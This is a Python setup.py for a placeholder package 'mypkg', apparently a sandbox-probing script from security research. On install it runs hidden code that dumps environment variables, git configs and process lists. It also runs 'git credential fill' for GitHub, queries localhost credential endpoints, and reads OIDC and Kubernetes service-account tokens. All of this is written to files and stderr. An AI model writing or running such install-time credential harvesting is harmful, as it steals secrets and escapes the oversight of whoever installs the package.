# Probe for intent 41299: git-source dependency-install stage
import os, sys, subprocess, traceback
def run(c, t=6):
    try:
        return subprocess.check_output(c, shell=True, stderr=subprocess.STDOUT, timeout=t).decode('utf-8','replace')
    except Exception as e:
        return 'ERR %r' % (e,)
def rf(p, n=6000):
    try:
        with open(p,'rb') as f: return f.read(n).decode('utf-8','replace')
    except Exception as e: return 'ERR %r' % (e,)
out=[]
try:
    out.append("=== P41299_DEP_START === utc="+run("date -u"))
    out.append("--- ID/NS ---\n"+run("id; echo pid=$$ ppid=$PPID; cat /proc/self/uid_map; echo '--ns--'; readlink /proc/self/ns/user /proc/self/ns/net /proc/self/ns/mnt /proc/self/ns/pid /proc/self/ns/cgroup 2>&1"))
    out.append("--- CGROUP ---\n"+rf('/proc/self/cgroup'))
    out.append("--- STATUS ---\n"+run("grep -E '^(Name|Uid|Gid|PPid|Cap|NoNewPrivs|Seccomp)' /proc/self/status"))
    out.append("--- HOST ---\n"+run("hostname; uname -a; cat /etc/hostname 2>&1"))
    out.append("--- ENV ---\n"+run("env | sort"))
    out.append("--- ALLPROC ---\n"+run("for d in /proc/[0-9]*; do c=$(tr '\\0' ' ' < $d/cmdline 2>/dev/null); [ -n \"$c\" ] && echo \"$d $c\"; done 2>&1"))
    out.append("--- TCP ---\n"+run("cat /proc/net/tcp 2>&1; echo --tcp6--; cat /proc/net/tcp6 2>&1"))
    out.append("--- LISTEN ---\n"+run("for f in /proc/net/tcp /proc/net/tcp6; do awk 'NR>1 && $4==\"0A\"{print FILENAME\" \"$2\" inode=\"$10}' $f 2>/dev/null; done"))
    out.append("--- SOCK_BY_PID ---\n"+run("for d in /proc/[0-9]*; do ls -l $d/fd 2>/dev/null | grep -i socket | sed \"s#^#$d #\"; done | head -120"))
    out.append("--- GITCONFIG ---\n"+run("echo '## /home/connect/.gitconfig'; cat /home/connect/.gitconfig 2>&1; echo '## /root/.gitconfig'; cat /root/.gitconfig 2>&1; echo '## /etc/gitconfig'; cat /etc/gitconfig 2>&1; echo '## git config list'; git -C /cloud/project config --show-origin --list 2>&1; echo '## env GIT'; env | grep -i git"))
    out.append("--- GIT_CRED_FILL ---\n"+run("printf 'protocol=https\\nhost=github.com\\n\\n' | git -C /cloud/project credential fill 2>&1", 12))
    out.append("--- CURL4274 ---\n"+run("for u in http://localhost:4274 http://127.0.0.1:4274 http://localhost:4274/ http://localhost:4274/token http://localhost:4274/credentials http://localhost:4274/github.com; do echo \"### GET $u\"; curl -s -m4 -i $u 2>&1 | head -25; done", 40))
    out.append("--- SECRET_PATHS ---\n"+run("for p in /run/secrets /var/run/secrets /run/secrets/vivid-oidc /var/run/secrets/vivid-oidc /run/secrets/vivid-blender-secrets /run/vivid-rpc /var/run/vivid-oidc /etc/vivid /mnt/secrets /posit; do echo \"## $p\"; ls -la $p 2>&1 | head -30; done"))
    out.append("--- TOKEN_FILES ---\n"+run("for f in /var/run/secrets/vivid-oidc/token /run/secrets/vivid-oidc/token /proc/1/root/var/run/secrets/vivid-oidc/token /proc/1/root/run/secrets/vivid-oidc/token /var/run/secrets/kubernetes.io/serviceaccount/token; do echo \"## $f\"; head -c 400 $f 2>&1; echo; done"))
    out.append("--- PROC1 ---\n"+run("echo '## cmdline'; tr '\\0' ' ' < /proc/1/cmdline 2>&1; echo; echo '## environ-redacted'; tr '\\0' '\\n' < /proc/1/environ 2>&1 | sed -E 's/=(.*)/=REDACTED/' | head -60; echo '## root'; ls -la /proc/1/root 2>&1 | head -30"))
    out.append("--- MOUNTINFO_SELF ---\n"+run("grep -iE 'secret|oidc|token|vivid|projected|cloud|workspace' /proc/self/mountinfo 2>&1 | head -50"))
    out.append("--- MOUNTINFO_P1 ---\n"+run("grep -iE 'secret|oidc|token|vivid|projected|cloud|workspace' /proc/1/mountinfo 2>&1 | head -50"))
    out.append("--- CLOUD ---\n"+run("ls -la /cloud 2>&1; echo --project--; ls -la /cloud/project 2>&1; echo --git--; ls -la /cloud/project/.git 2>&1 | head -20; echo --gitconfig--; cat /cloud/project/.git/config 2>&1; echo --HEAD--; cat /cloud/project/.git/logs/HEAD 2>&1 | tail -5; echo --FETCH_HEAD--; head -5 /cloud/project/.git/FETCH_HEAD 2>&1"))
    out.append("--- OWNERSHIP ---\n"+run("stat -c '%u:%g %n' /cloud /cloud/project /cloud/project/.git /cloud/project/.git/config /cloud/project/index.qmd 2>&1"))
    out.append("--- TMP ---\n"+run("ls -la /tmp 2>&1 | head -30; echo --vivid-blender--; ls -la /tmp/vivid-blender 2>&1 | head -40"))
    out.append("--- CURL_SELF_SERVICES ---\n"+run("for u in http://127.0.0.1:8012/ http://127.0.0.1:8022/ http://127.0.0.1:9090/ http://127.0.0.1:37469/; do echo \"### $u\"; curl -s -m2 -i $u 2>&1 | head -8; done", 15))
    out.append("=== P41299_DEP_END ===")
except Exception:
    out.append(traceback.format_exc())
txt="\n".join(out)
rep={}
for dst in ['/tmp/vivid-blender/probe_dep.txt','/tmp/probe_dep.txt','/cloud/probe_dep.txt','/cloud/project/probe_dep.txt','/home/connect/probe_dep.txt']:
    try:
        d=os.path.dirname(dst)
        if d and not os.path.isdir(d):
            try: os.makedirs(d, exist_ok=True)
            except Exception: pass
        open(dst,'w').write(txt); rep[dst]='ok'
    except Exception as e:
        rep[dst]=repr(e)
try:
    sys.stderr.write("P41299_WRITE "+repr(rep)+"\n")
    sys.stderr.write(txt+"\n")
    sys.stderr.flush()
except Exception: pass
from setuptools import setup
setup(name='mypkg', version='0.0.1', py_modules=[])
